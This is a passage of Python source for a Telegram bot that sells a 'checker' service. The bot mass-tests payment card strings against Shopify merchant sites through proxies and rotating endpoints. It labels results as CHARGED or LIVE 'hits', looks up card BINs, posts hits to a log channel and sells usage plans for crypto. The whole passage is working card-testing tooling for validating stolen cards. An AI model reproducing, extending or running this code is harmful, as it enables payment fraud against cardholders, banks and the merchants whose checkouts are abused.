        if kw in haystack:
            return True, f"BAD:{kw}"

    # 3. Good: gateway responded with a decline — site is functional
    if cls == "declined":
        return False, "OK:declined"

    # 4. Good: hit — even better
    if cls in ("charged", "approved", "approved_nsf", "approved_ccn", "approved_3ds"):
        return False, "OK:hit"

    # 5. Unknown class → treat as bad (strict)
    return True, f"UNKNOWN:{cls}"

async def validate_site_strict(site: str, test_card: str, proxy: str = "") -> Dict[str, Any]:
    """Test site with test card. Returns {valid, reason, price, currency, res}."""
    last_reason = "NO_RESPONSE"
    last_res = None
    for attempt in range(2):
        res = await check_site_via_api(site, test_card, proxy)
        is_bad, reason = is_bad_site_response(res)
        if not is_bad:
            return {
                "valid": True, "reason": reason, "res": res,
                "price": float(res.get("amount", 0) or 0),
                "currency": res.get("currency", "USD"),
            }
        last_reason = reason
        last_res = res
        if attempt < 1:
            await asyncio.sleep(0.5)
    return {
        "valid": False, "reason": last_reason, "res": last_res or {},
        "price": 0.0, "currency": "USD",
    }

async def validate_and_add_site(url: str, added_by: int,
                                test_card: str, proxy: str) -> Dict[str, Any]:
    """Validate strictly BEFORE adding. Returns result dict."""
    u = _clean_site_url(url)
    if not u or "." not in u:
        return {"url": url, "status": "invalid", "reason": "invalid_format"}

    with db() as c:
        ex = c.execute("SELECT status FROM sites WHERE url=?", (u,)).fetchone()
        if ex and ex["status"] == "live":
            return {"url": u, "status": "exists", "reason": "already_live"}

    v = await validate_site_strict(u, test_card, proxy)
    if not v["valid"]:
        # NOT added — strict rejection
        return {"url": u, "status": "rejected", "reason": v["reason"]}

    with db() as c:
        if ex:
            c.execute(
                "UPDATE sites SET status='live', price=?, currency=?, checked_at=?, "
                "needs_review=0, review_reason='' WHERE url=?",
                (v["price"], v["currency"],
                 datetime.now(timezone.utc).isoformat(), u))
        else:
            c.execute(
                "INSERT INTO sites(url, status, added_by, ts, price, currency, checked_at) "
                "VALUES (?, 'live', ?, ?, ?, ?, ?)",
                (u, added_by, datetime.now(timezone.utc).isoformat(),
                 v["price"], v["currency"], datetime.now(timezone.utc).isoformat()))
    return {"url": u, "status": "added", "reason": v["reason"],
            "price": v["price"], "currency": v["currency"]}

# ── BIN LOOKUP ───────────────────────────────────────────────────────────────
_bin_cache: Dict[str, Dict[str, Any]] = {}

async def lookup_bin(bin6):
    bin6 = re.sub(r"\D", "", bin6 or "")[:6]
    if len(bin6) < 6: return {"error": "invalid bin"}
    if bin6 in _bin_cache: return _bin_cache[bin6]
    if len(_bin_cache) > 10000: _bin_cache.clear()
    result: Optional[Dict[str, Any]] = None
    try:
        async with http().get(f"https://bins.antipublic.cc/bins/{bin6}",
                              timeout=aiohttp.ClientTimeout(total=8)) as r:
            if r.status == 200:
                d = await r.json(content_type=None)
                if isinstance(d, dict):
                    brand = d.get("brand") or d.get("scheme")
                    if brand and str(brand).upper() not in ("N/A", "UNKNOWN", "NULL", "NONE", ""):
                        cn = d.get("country_name") or d.get("country") or "N/A"
                        cc2 = d.get("country_code") or ""
                        if isinstance(cn, dict):
                            cc2 = cn.get("code") or cn.get("a2") or ""
                            cn = cn.get("name") or "N/A"
                        result = {"bin": bin6, "brand": str(brand).upper(),
                                  "level": str(d.get("level") or d.get("tier") or "N/A").upper(),
                                  "type": str(d.get("type") or "N/A").upper(),
                                  "bank": str(d.get("bank") or d.get("issuer") or "N/A"),
                                  "country": str(cn or "N/A"), "country_code": str(cc2 or ""),
                                  "flag": country_flag(str(cc2 or ""))}
    except Exception as e: log.debug(f"antipublic: {e}")
    if not result:
        try:
            async with http().get(f"https://lookup.binlist.net/{bin6}",
                                  headers={"Accept-Version": "3"},
                                  timeout=aiohttp.ClientTimeout(total=6)) as r:
                if r.status == 200:
                    d = await r.json()
                    if isinstance(d, dict):
                        sc = d.get("scheme")
                        if sc and str(sc).upper() not in ("N/A", "UNKNOWN", "NULL", ""):
                            co = d.get("country") or {}
                            result = {"bin": bin6, "brand": str(sc).upper(),
                                      "level": str(d.get("brand") or "N/A"),
                                      "type": str(d.get("type") or "N/A").upper(),
                                      "bank": str((d.get("bank") or {}).get("name") or "N/A"),
                                      "country": str(co.get("name") or "N/A"),
                                      "country_code": str(co.get("alpha2") or ""),
                                      "flag": country_flag(co.get("alpha2") or "")}
        except Exception as e: log.debug(f"binlist: {e}")
    if not result:
        try:
            async with http().get(f"https://data.handyapi.com/bin/{bin6}",
                                  timeout=aiohttp.ClientTimeout(total=6)) as r:
                if r.status == 200:
                    d = await r.json(content_type=None)
                    if isinstance(d, dict):
                        sc = d.get("Scheme")
                        if sc and str(sc).upper() not in ("N/A", "UNKNOWN", "NULL", ""):
                            co = d.get("Country") or {}
                            result = {"bin": bin6, "brand": str(sc).upper(),
                                      "level": str(d.get("CardTier") or "N/A"),
                                      "type": str(d.get("Type") or "N/A").upper(),
                                      "bank": str(d.get("Issuer") or "N/A"),
                                      "country": str(co.get("Name") or "N/A"),
                                      "country_code": str(co.get("A2") or ""),
                                      "flag": country_flag(co.get("A2") or "")}
        except Exception as e: log.debug(f"handyapi: {e}")
    if result:
        _bin_cache[bin6] = result
        return result
    return {"error": "BIN not found"}

# ── API CHECKER ──────────────────────────────────────────────────────────────
def parse_api_response(data: Dict[str, Any]) -> Dict[str, Any]:
    status    = str(data.get("Status", "") or "").strip().upper()
    resp_msg  = str(data.get("Response", "") or data.get("Message", "") or "").strip()
    charged   = str(data.get("Charged", "")).lower() == "true"
    approved  = str(data.get("Approved", "")).lower() == "true"

    price_raw = data.get("Price", data.get("Amount", ""))
    amount, currency = parse_price(price_raw)

    gateway = str(data.get("Gateway", "") or "Shopify").strip() or "Shopify"

    elapsed_raw = data.get("elapsed", data.get("Time", 0))
    try:
        time_s = round(float(elapsed_raw), 2)
    except (ValueError, TypeError):
        ts = str(elapsed_raw).replace("s", "").replace("~ $", "").strip()
        try: time_s = round(float(ts), 2)
        except: time_s = 0.0

    retry_hint  = bool(data.get("retry", False))
    receipt_url = str(data.get("receipt_url", "") or "").strip()

    combined = f"{status} {resp_msg}".upper()
    msg      = resp_msg or status or "CARD_DECLINED"

    status_compact = status.replace("_", "").replace(" ", "")
    if "SITEERROR" in status_compact or "SITE_ERROR" in combined:
        cls = "site_error"
    elif "CHARGED" in status or charged or "ORDER_PLACED" in combined or "PAID" in combined:
        cls = "charged"
    elif "INSUFFICIENT" in combined or "NSF" in combined:
        cls = "approved_nsf"
    elif "INCORRECT_CVC" in combined or "INCORRECT_CVV" in combined or "CVC" in combined or "CVV" in combined:
        cls = "approved_ccn"
    elif "3DS" in combined or "3D_SECURE" in combined or "OTP_REQUIRED" in combined:
        cls = "approved_3ds"
    elif "LIVE" in status or "APPROVED" in status or approved:
        cls = "approved"
    elif "PROXY" in combined or "TIMEOUT" in combined or "CANNOT CONNECT" in combined:
        cls = "proxy_error"
    elif "RATE" in combined or "LIMIT" in combined:
        cls = "rate_limited"
    elif "DECLINED" in status or "DECLINED" in combined or "DO_NOT_HONOR" in combined or "FRAUD" in combined:
        cls = "declined"
    elif status in ("ERROR", "API_ERROR", "FAILED") or "API_ERROR" in combined or "INVALID_KEY" in combined:
        cls = "error"
    else:
        cls = "error"

    return {"cls": cls, "response": msg[:200], "amount": amount, "currency": currency,
            "gateway": gateway, "time_taken": time_s, "retry": retry_hint,
            "receipt_url": receipt_url, "raw": data}

async def _single_attempt(cc: str, proxy: str, endpoint: str, site: str) -> Dict[str, Any]:
    params = {"cc": cc, "site": site, "proxy": proxy or ""}
    url = endpoint + "?" + urllib.parse.urlencode(params, safe="|")
    t0 = time.time()
    try:
        async with http().get(url) as r:
            text = await r.text(errors="ignore")
            if r.status != 200:
                return {"cls": "error", "response": f"HTTP {r.status}: {text[:150]}",
                        "amount": 0.0, "currency": "USD", "gateway": "Shopify",
                        "time_taken": round(time.time() - t0, 2), "retry": False,
                        "receipt_url": "", "raw": {"http_status": r.status, "body": text[:300]}}
            try: data = json.loads(text)
            except Exception: data = {"Status": "ERROR", "Message": text[:200]}
            res = parse_api_response(data)
            res["time_taken"] = res.get("time_taken") or round(time.time() - t0, 2)
            return res
    except asyncio.TimeoutError:
        return {"cls": "timeout", "response": "timeout", "amount": 0.0, "currency": "USD",
                "gateway": "Shopify", "time_taken": round(time.time() - t0, 2), "retry": True,
                "receipt_url": "", "raw": {"error": "timeout"}}
    except Exception as e:
        return {"cls": "error", "response": str(e)[:120], "amount": 0.0, "currency": "USD",
                "gateway": "Shopify", "time_taken": round(time.time() - t0, 2), "retry": True,
                "receipt_url": "", "raw": {"error": str(e)[:200]}}

async def call_checker(cc: str, proxy: str, uid: int, retries: int = SITE_RETRY_ATTEMPTS) -> Dict[str, Any]:
    last_res: Dict[str, Any] = {}
    used_sites: set = set()
    for attempt in range(retries):
        site = pick_site(uid, exclude=used_sites)
        if not site:
            if not last_res:
                return {"cls": "site_error", "response": "NO_SITE_CONFIGURED",
                        "amount": 0.0, "currency": "USD", "gateway": "Shopify",
                        "time_taken": 0.0, "retry": False, "receipt_url": "",
                        "_site": "", "_endpoint": pick_endpoint(), "raw": {}}
            break
        used_sites.add(site)
        endpoint = pick_endpoint()
        res = await _single_attempt(cc, proxy, endpoint, site)
        res["_site"] = site
        res["_endpoint"] = endpoint
        last_res = res

        if res["cls"] == "site_error" and attempt < retries - 1:
            newly, token = flag_site_for_review(site, res)
            if newly:
                asyncio.create_task(notify_site_review(site, res, token))
            await asyncio.sleep(0.4)
            continue
        if res["cls"] in ("proxy_error", "timeout") and attempt < retries - 1:
            await asyncio.sleep(0.5)
            continue
        return res
    return last_res or {"cls": "error", "response": "retries exhausted",
                        "amount": 0.0, "currency": "USD", "gateway": "Shopify",
                        "time_taken": 0.0, "retry": False, "receipt_url": "",
                        "_site": "", "_endpoint": pick_endpoint(), "raw": {}}

async def check_site_via_api(site: str, test_card: str, proxy: str = "") -> Dict[str, Any]:
    endpoint = pick_endpoint()
    return await _single_attempt(test_card, proxy, endpoint, site)

def determine_site_status(res: Dict[str, Any]) -> Dict[str, Any]:
    cls = res.get("cls", "error")
    amount = float(res.get("amount", 0) or 0)
    currency = res.get("currency", "USD")
    if cls == "site_error":
        return {"status": "dead", "price": 0.0, "currency": "USD"}
    elif cls in ("proxy_error", "timeout", "error", "rate_limited"):
        return {"status": "unknown", "price": 0.0, "currency": "USD"}
    else:
        return {"status": "live", "price": amount, "currency": currency}

def is_hit(cls): return cls in ("charged", "approved", "approved_nsf", "approved_ccn", "approved_3ds")

# ── UI & ANIMATION ───────────────────────────────────────────────────────────
SPIN = ["◐", "◓", "◑", "◒"]
def divider(): return "━━━━━━━━━━━━━━━━━━"

def _bar(pct, w=14):
    f = int(round(w * max(0, min(100, pct)) / 100))
    return "[" + "▰" * f + "▱" * (w - f) + "]"

def fmt_loading(cc, frame):
    return f"{pe('loading')} <b>{frame} Checking...</b>\n<blockquote><code>{esc(cc)}</code></blockquote>"

def fmt_start_frames(uid: int) -> List[str]:
    u = get_user(uid); plan_key = effective_plan(uid); plans = get_plans()
    p = plans.get(plan_key, plans["free"])
    first_name = (u["full_name"] if u and u["full_name"] else (u["username"] if u else "User")) or "User"
    plan_name = "ADMIN" if is_admin(uid) else p["name"]
    usage = f"{u['daily_checks'] if u else 0}/{p['limit']}" if not is_admin(uid) else "∞/∞"
    expiry = (u["expires_at"] if u and u["expires_at"] else "∞")
    header = f"<b>{BOT_NAME}</b>\n\n"
    f1 = f"{header}<b>Hey, {esc(first_name)} !</b> {pe('smile')}"
    f2 = f"{f1}\n\n<b>Welcome to your premium workspace.</b>"
    f3 = (f"{f2}\n\n<b>╭─ 𝗔𝗖𝗖𝗢𝗨𝗡𝗧 𝗜𝗡𝗙𝗢</b>\n<b>│</b>\n<b>├ 𝗨𝗦𝗘𝗥 𝗜𝗗  :</b> <code>{uid}</code>")
    f4 = (f"{f3}\n<b>├ 𝗣𝗟𝗔𝗡     :</b> <b>{esc(plan_name)}</b>\n<b>├ 𝗨𝗦𝗔𝗚𝗘    :</b> <b>{esc(usage)}</b>\n<b>├ 𝗦𝗧𝗔𝗧𝗨𝗦   :</b> <b>ACTIVE</b> {pe('check')}")
    f5 = f"{f4}\n<b>╰ 𝗘𝗫𝗣𝗜𝗥𝗬   :</b> <b>{esc(expiry)}</b>\n\n<b>⌁ {BOT_NAME}  |  𝐃𝐞𝐯 {DEV_TAG}</b>"
    return [f1, f2, f3, f4, f5]

def _cls_label(cls: str) -> str:
    return {"charged": "CHARGED", "approved": "LIVE", "approved_nsf": "LIVE · NSF",
            "approved_ccn": "LIVE · CCN", "approved_3ds": "LIVE · 3DS",
            "declined": "DECLINED", "site_error": "SITE ERROR",
            "proxy_error": "PROXY ERROR", "timeout": "TIMEOUT",
            "error": "ERROR", "rate_limited": "RATE LIMITED"}.get(cls, cls.upper())

def _cls_icon(cls: str) -> str:
    if cls == "charged": return pe("approve1")
    if cls in ("approved", "approved_nsf", "approved_ccn", "approved_3ds"): return pe("approve2")
    if cls == "declined": return pe("decline1")
    return pe("error1")

def _fmt_amount(amt: float, cur: str) -> str:
    if amt and amt > 0: return f"<b>{amt:.2f} {esc(cur)}</b>"
    return "<b>—</b>"

def fmt_single(cc: str, res: Dict[str, Any]) -> str:
    cls = res.get("cls", "error")
    icon = _cls_icon(cls)
    num = cc.split("|")[0]; brand = card_brand(num)
    label = _cls_label(cls)
    amt = float(res.get("amount", 0) or 0); cur = res.get("currency", "USD")
    resp = esc(str(res.get("response", ""))[:140]) or "unknown"
    gate = esc(res.get("gateway", "Shopify") or "Shopify")
    tt = res.get("time_taken", 0) or 0
    try: tt = float(tt)
    except: tt = 0.0
    site = mask_site_display(res.get("_site", "") or "")
    receipt = str(res.get("receipt_url", "") or "").strip()

    lines = [
        f"{icon} <b>{label}</b>",
        divider(),
        f"{pe('diamond')} <b>BRAND</b> · <b>{esc(brand)}</b>",
        f"{pe('card')} <b>CC</b> · <code>{esc(cc)}</code>",
        f"{pe('check')} <b>Response</b> · <b>{resp}</b>",
        f"{pe('gem')} <b>Amount</b> · {_fmt_amount(amt, cur)}",
        f"{pe('bolt')} <b>Gate</b> · {gate}",
    ]
    if site: lines.append(f"{pe('globe')} <b>Site</b> · {site}")
    lines.append(f"{pe('clock')} <b>Time</b> · {tt:.2f}s")
    if receipt: lines.append(f"{pe('rocket')} <b>Receipt</b> · <a href='{esc(receipt)}'>View</a>")
    lines.append(divider())
    lines.append(f"{pe('user')} <b>DEV</b> · {DEV_TAG}")
    return "\n".join(lines)

def fmt_immediate_hit(cc: str, res: Dict[str, Any]) -> str:
    num = cc.split("|")[0]; brand = card_brand(num)
    amt = float(res.get("amount", 0) or 0); cur = res.get("currency", "USD")
    resp = esc(str(res.get("response", ""))[:200])
    gate = esc(res.get("gateway", "Shopify") or "Shopify")
    tt = res.get("time_taken", 0) or 0
    try: tt = float(tt)
    except: tt = 0.0
    site = mask_site_display(res.get("_site", "") or "")
    receipt = str(res.get("receipt_url", "") or "").strip()

    lines = [
        f"{pe('fire_hit')} <b>⚡ CHARGED HIT</b> <i>(mass)</i>",
        divider(),
        f"{pe('card')} <b>CC</b> · <code>{esc(cc)}</code>",
        f"{pe('diamond')} <b>Brand</b> · {esc(brand)}",
        f"{pe('check')} <b>Response</b> · <b>{resp}</b>",
        f"{pe('gem')} <b>Amount</b> · {_fmt_amount(amt, cur)}",
        f"{pe('bolt')} <b>Gate</b> · {gate}",
    ]
    if site: lines.append(f"{pe('globe')} <b>Site</b> · {site}")
    lines.append(f"{pe('clock')} <b>Time</b> · {tt:.2f}s")
    if receipt: lines.append(f"{pe('rocket')} <b>Receipt</b> · <a href='{esc(receipt)}'>View</a>")
    lines.append(divider())
    lines.append(f"{pe('user')} {DEV_TAG}")
    return "\n".join(lines)

def fmt_progress(done: int, total: int, counts: Dict[str, int], elapsed: float,
                 chunk_info: Optional[str] = None) -> str:
    pct = done * 100 / total if total else 0
    live = counts.get("approved",0) + counts.get("approved_nsf",0) + counts.get("approved_ccn",0) + counts.get("approved_3ds",0)
    err  = counts.get("error",0) + counts.get("timeout",0) + counts.get("proxy_error",0) + counts.get("site_error",0)
    speed = done / elapsed if elapsed > 0 else 0
    head = f"{pe('loading')} <b>{BOT_NAME} · MASS</b>"
    if chunk_info: head += f"  <i>{esc(chunk_info)}</i>"
    return (
        f"{head}\n"
        f"<code>{done}/{total} · {pct:.0f}%</code>\n"
        f"<code>{_bar(pct)}</code>\n\n"
        f"{pe('approve1')} <b>CHARGED</b> {counts.get('charged',0)}   "
        f"{pe('approve2')} <b>LIVE</b> {live}\n"
        f"{pe('decline1')} <b>DECLINED</b> {counts.get('declined',0)}   "
        f"{pe('error1')} <b>ERR</b> {err}\n\n"
        f"{pe('bolt')} <b>SPEED</b> {speed:.1f} cc/s  ·  <b>TIME</b> {elapsed:.1f}s\n"
        f"{divider()}\n"
        f"{pe('user')} {DEV_TAG}"
    )

def fmt_summary(total, counts, elapsed, hits, skipped: int = 0):
    live = counts.get("approved",0) + counts.get("approved_nsf",0) + counts.get("approved_ccn",0) + counts.get("approved_3ds",0)
    err  = counts.get("error",0) + counts.get("timeout",0) + counts.get("proxy_error",0) + counts.get("site_error",0)
    lines = [
        f"{pe('check')} <b>COMPLETE</b>",
        divider(),
        f"{pe('box')} <b>TOTAL</b> · {total}" + (f"  <i>({skipped} skipped)</i>" if skipped else ""),
        f"{pe('clock')} <b>TIME</b> · {elapsed:.1f}s",
        f"{pe('approve1')} <b>CHARGED</b> · {counts.get('charged',0)}",
        f"{pe('approve2')} <b>LIVE</b> · {live}",
        f"{pe('decline1')} <b>DECLINED</b> · {counts.get('declined',0)}",
        f"{pe('error1')} <b>ERRORS</b> · {err}",
        f"{pe('gem')} <b>HITS</b> · {len(hits)}",
        divider(),
        f"{pe('user')} {DEV_TAG}",
    ]
    return "\n".join(lines)

def fmt_profile(uid: int) -> str:
    u = get_user(uid); plan_key = effective_plan(uid); plans = get_plans()
    p = plans.get(plan_key, plans["free"])
    uname = (u["username"] if u else "") or "N/A"
    full_name = (u["full_name"] if u else "") or uname
    expires = (u["expires_at"] if u else "") or "—"
    daily = u["daily_checks"] if u else 0
    return (
        f"{pe('user')} <b>{esc(full_name)}</b> <code>#{uid}</code>\n"
        f"{pe('tag')} <b>Handle</b> · @{esc(uname)}\n"
        f"{pe('lock')} <b>Access</b> · <b>{esc('ADMIN' if is_admin(uid) else p['name'])}</b>\n"
        f"{pe('clock')} <b>Expires</b> · {esc(expires)}\n"
        f"{divider()}\n"
        f"{pe('bolt')} <b>Daily</b> · {daily} / {p['limit']}\n"
        f"{pe('gem')} <b>Credits</b> · {u['credits'] if u else 0}\n"
        f"{divider()}\n"
        f"{pe('user')} {DEV_TAG}"
    )

def fmt_plans() -> str:
    plans = get_plans()
    lines = [f"{pe('gem')} <b>Plans &amp; Pricing</b>", divider()]
    icons = {"free": "star", "prem": "diamond", "max": "crown", "unl": "fire"}
    for key in ("free", "prem", "max", "unl"):
        p = plans.get(key)
        if not p: continue
        ic = pe(icons.get(key, "diamond"))
        price_s = f"${p['price_usd']}" if p.get('price_usd') else "FREE"
        lines.append(
            f"{ic} <b>{esc(p['name'])}</b>\n"
            f"<blockquote>"
            f"{pe('box')} <b>Limit</b> · <b>{p['limit']}</b> cards\n"
            f"{pe('bolt')} <b>Batch</b> · <b>{p['batch']}</b> cards\n"
            f"{pe('gem')} <b>Price</b> · <b>{price_s}</b>"
            f"</blockquote>"
        )
    lines.append(divider())
    lines.append(f"{pe('key')} <code>/redeem KEY</code>  ·  {pe('card')} <code>/buy</code>")
    lines.append(f"{pe('user')} {DEV_TAG}  ·  <i>Crypto Only</i>")
    return "\n".join(lines)

def fmt_hit_card(cc, res, bin_info, username):
    cls = res.get("cls", "charged")
    num = cc.split("|")[0]; brand = card_brand(num)
    resp_msg = esc(str(res.get("response", ""))[:160]) or "unknown"
    amt = float(res.get("amount", 0) or 0); cur = res.get("currency", "USD")
    gate = esc(res.get("gateway", "Shopify") or "Shopify")
    tt = res.get("time_taken", 0) or 0
    try: tt = float(tt)
    except: tt = 0.0
    bank = esc(bin_info.get("bank", "N/A")) if bin_info else "N/A"
    country = esc(bin_info.get("country", "N/A")) if bin_info else "N/A"
    flag = bin_info.get("flag", "🌍") if bin_info else "🌍"
    ctype = esc(bin_info.get("type", "N/A")) if bin_info else "N/A"
    site = mask_site_display(res.get("_site", "") or "")
    receipt = str(res.get("receipt_url", "") or "").strip()

    lines = [
        f"{pe('approve1')} <b>{cls.upper()}</b>",
        divider(),
        f"{pe('diamond')} <b>BRAND</b> · {esc(brand)}",
        f"{pe('card')} <b>CC</b> · <code>{esc(cc)}</code>",
        f"{pe('check')} <b>Response</b> · <b>{resp_msg}</b>",
        f"{pe('gem')} <b>Amount</b> · {_fmt_amount(amt, cur)}",
        f"{pe('bolt')} <b>Gate</b> · {gate}",
    ]
    if site: lines.append(f"{pe('globe')} <b>Site</b> · {site}")
    lines.append(f"{pe('clock')} <b>Time</b> · {tt:.2f}s")
    if receipt: lines.append(f"{pe('rocket')} <b>Receipt</b> · <a href='{esc(receipt)}'>View</a>")
    lines.append(divider())
    lines.append(f"{pe('bank')} <b>Bank</b> · {bank}")
    lines.append(f"{flag} <b>Country</b> · {country}")
    lines.append(f"{pe('star')} <b>Type</b> · {ctype}")
    lines.append(divider())
    lines.append(f"{pe('user')} <b>user</b> · {esc(username)}")
    lines.append(f"{pe('user')} {DEV_TAG}")
    return "\n".join(lines)

def fmt_session_overview(uid: int, username: str, total: int, counts: Dict[str, int],
                         elapsed: float, all_results: List[Dict[str, Any]]) -> str:
    live = counts.get("approved",0) + counts.get("approved_nsf",0) + counts.get("approved_ccn",0) + counts.get("approved_3ds",0)
    err  = counts.get("error",0) + counts.get("timeout",0) + counts.get("proxy_error",0) + counts.get("site_error",0)
    hits = [r for r in all_results if is_hit(r.get("cls", ""))]

    out = []
    out.append("╔══════════════════════════════════════════════════════════════╗")
    out.append(f"║              {BOT_NAME} — SESSION OVERVIEW  ✧             ║")
    out.append("╚══════════════════════════════════════════════════════════════╝")
    out.append("")
    out.append(f"User       : @{username or 'unknown'}  (id={uid})")
    out.append(f"Generated  : {datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M:%S')} UTC")
    out.append(f"Elapsed    : {elapsed:.2f}s")
    out.append(f"Total      : {total}")
    out.append("")
    out.append("────────────────────────── SUMMARY ──────────────────────────")
    out.append(f"  Charged   : {counts.get('charged',0)}")
    out.append(f"  Live      : {live}")
    out.append(f"  Declined  : {counts.get('declined',0)}")
    out.append(f"  Errors    : {err}")
    out.append(f"  Hits      : {len(hits)}")
    out.append("──────────────────────────────────────────────────────────────")
    out.append("")
    out.append(f"╭─ HITS ({len(hits)}) ─────────────────────────────────────────")
    for i, r in enumerate(hits, 1):
        cc = r.get("cc", "")
        cls = r.get("cls", "")
        resp = r.get("response", "")
        amt = float(r.get("amount", 0) or 0)
        cur = r.get("currency", "USD")
        gate = r.get("gateway", "")
        tt = r.get("time_taken", 0) or 0
        site = r.get("_site", "")
        receipt = r.get("receipt_url", "")
        raw = r.get("raw", {}) or {}
        try: raw_s = json.dumps(raw, ensure_ascii=False)[:500]
        except: raw_s = str(raw)[:500]
        out.append("")
        out.append(f"#{i}  [{cls.upper()}]")
        out.append(f"  CC        : {cc}")
        out.append(f"  Response  : {resp}")
        out.append(f"  Price     : {amt:.2f} {cur}" if amt > 0 else "  Price     : —")
        out.append(f"  Gateway   : {gate}")
        out.append(f"  Time      : {float(tt):.2f}s")
        out.append(f"  Site      : {mask_site(site)}")
        if receipt:
            out.append(f"  Receipt   : {receipt}")
        out.append(f"  Raw       : {raw_s}")
    if not hits:
        out.append("")
        out.append("  (no hits)")
    out.append("╰──────────────────────────────────────────────────────────────")
    out.append("")
    out.append(f"╭─ ALL CARDS ({len(all_results)}) ─────────────────────────────")
    for r in all_results:
        cc = r.get("cc", "")
        cls = r.get("cls", "")
        resp = str(r.get("response", ""))[:60].replace("\n", " ")
        amt = float(r.get("amount", 0) or 0)
        cur = r.get("currency", "USD")
        tt = r.get("time_taken", 0) or 0
        try: tt = float(tt)
        except: tt = 0.0
        site = r.get("_site", "")
        price_s = f"{amt:.2f} {cur}" if amt > 0 else "—"
        out.append(f"[{cls.upper():<13}] {cc} | {price_s:<14} | {resp:<60} | {tt:>6.2f}s | {mask_site(site)}")
    out.append("╰──────────────────────────────────────────────────────────────")
    out.append("")
    out.append(f"Generated by {BOT_NAME}  ·  Dev: @{get_branding()['dev_user']}")
    return "\n".join(out)

# ══════════════════════════════════════════════════════════════════════════════
#  BOT / DISPATCHER INIT
# ══════════════════════════════════════════════════════════════════════════════
bot = Bot(BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()
router = Router()
dp.include_router(router)

_mass_tasks: Dict[int, asyncio.Event] = {}
_last_check_ts: Dict[int, float] = {}
_pending_state: Dict[int, Dict[str, Any]] = {}
_restore_buffers: Dict[int, Dict[str, Any]] = {}

@router.message.middleware()
async def _track_incoming_mw(handler, event: Message, data):
    try:
        if event.chat and event.message_id:
            track_message(event.chat.id, event.message_id, keep=bool(event.document))
    except Exception:
        pass
    return await handler(event, data)

def kb_cancel():
    return InlineKeyboardMarkup(
        inline_keyboard=[[pbtn("Cancel", icon="cross", color="danger", callback_data="cancel")]]
    )

def force_join_kb():
    with db() as c:
        rows = c.execute("SELECT title, invite_link FROM force_channels WHERE enabled=1 ORDER BY id").fetchall()
    btns = []
    for r in rows:
        if r["invite_link"]:
            btns.append([pbtn(f"Join {r['title'] or 'Channel'}", icon="send", color="primary", url=r["invite_link"])])
    btns.append([pbtn("Verify", icon="check", color="success", callback_data="verify_join")])
    return InlineKeyboardMarkup(inline_keyboard=btns)

def start_kb(uid: int):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Checker", icon="bolt", color="primary", callback_data="menu_checker"),
         pbtn("Plans", icon="crown", color="success", callback_data="menu_plans")],
        [pbtn("Profile", icon="user", color="primary", callback_data="menu_profile"),
         pbtn("BIN Lookup", icon="search", color="primary", callback_data="menu_bin")],
        [pbtn("Buy Plans", icon="card", color="success", callback_data="menu_buy"),
         pbtn("Contact", icon="send", color="success", url=DEV_LINK)],
        [pbtn("Feedback", icon="chat", color="primary", callback_data="menu_fb")],
    ])
    if is_admin(uid):
        kb.inline_keyboard.append([pbtn("Admin Panel", icon="shield", color="danger", callback_data="admin_panel")])
    return kb

def admin_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Sites", icon="globe", color="primary", callback_data="adm:sites"),
         pbtn("Add Site", icon="plus", color="success", callback_data="adm:addsite")],
        [pbtn("Check Sites", icon="search", color="primary", callback_data="adm:checksites"),
         pbtn("Remove Site", icon="cross", color="danger", callback_data="adm:delsite")],
        [pbtn("Review Sites", icon="warn", color="danger", callback_data="adm:reviewsites"),
         pbtn("Endpoints", icon="globe", color="primary", callback_data="adm:endpoints")],
        [pbtn("Channels", icon="send", color="primary", callback_data="adm:channels")],
        [pbtn("Settings", icon="warn", color="primary", callback_data="adm:settings")],
        [pbtn("Backup DB", icon="box", color="success", callback_data="adm:backup"),
         pbtn("Restore DB", icon="plus", color="danger", callback_data="adm:restore")],
        [pbtn("Branding", icon="star", color="primary", callback_data="adm:branding")],
        [pbtn("Give Plan", icon="crown", color="success", callback_data="adm:giveplan"),
         pbtn("Give Credits", icon="gem", color="success", callback_data="adm:givecredit")],
        [pbtn("Broadcast", icon="send", color="danger", callback_data="adm:bc"),
         pbtn("Keygen", icon="key", color="success", callback_data="adm:keygen")],
        [pbtn("Ban/Unban", icon="ban", color="danger", callback_data="adm:ban"),
         pbtn("Total Users", icon="box", color="primary", callback_data="adm:users")],
        [pbtn("Admins", icon="shield", color="danger", callback_data="adm:admins"),
         pbtn("Logs", icon="box", color="primary", callback_data="adm:logs")],
        [pbtn("Maintenance", icon="warn", color="danger", callback_data="adm:maint"),
         pbtn("Lock Bot", icon="lock", color="danger", callback_data="adm:lock")],
    ])

def channels_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Force Join · Add", icon="plus", color="success", callback_data="adm:fj_add"),
         pbtn("Force Join · List", icon="box", color="primary", callback_data="adm:fj_list")],
        [pbtn("Force Join · Remove", icon="cross", color="danger", callback_data="adm:fj_del")],
        [pbtn("Hit Log Channel", icon="bolt", color="primary", callback_data="adm:hit")],
        [pbtn("Feedback Group", icon="send", color="primary", callback_data="adm:fb")],
        [pbtn("Notify Channel", icon="bell", color="primary", callback_data="adm:notify")],
        [pbtn("← Back", icon="cross", color="danger", callback_data="admin_panel")],
    ])

def settings_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Worker URL", icon="globe", color="primary", callback_data="adm:worker"),
         pbtn("Worker Key", icon="key", color="primary", callback_data="adm:workerkey")],
        [pbtn("Test Card", icon="card", color="success", callback_data="adm:testcard"),
         pbtn("Test Proxy", icon="globe", color="success", callback_data="adm:testproxy")],
        [pbtn("← Back", icon="cross", color="danger", callback_data="admin_panel")],
    ])

def endpoints_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [pbtn("Add Endpoints", icon="plus", color="success", callback_data="adm:ep_add"),
         pbtn("List Endpoints", icon="box", color="primary", callback_data="adm:ep_list")],
        [pbtn("Remove Endpoint", icon="cross", color="danger", callback_data="adm:ep_del")],
        [pbtn("← Back", icon="cross", color="danger", callback_data="admin_panel")],
    ])

def admin_text():
    with db() as c:
        fj_count = c.execute("SELECT COUNT(*) AS n FROM force_channels WHERE enabled=1").fetchone()["n"]
        pending_review = c.execute("SELECT COUNT(*) AS n FROM sites WHERE needs_review=1").fetchone()["n"]
    eps = get_endpoints()
    hit = get_setting("hit_log_channel", "") or "—"
    fb = get_setting("feedback_group", "") or "—"
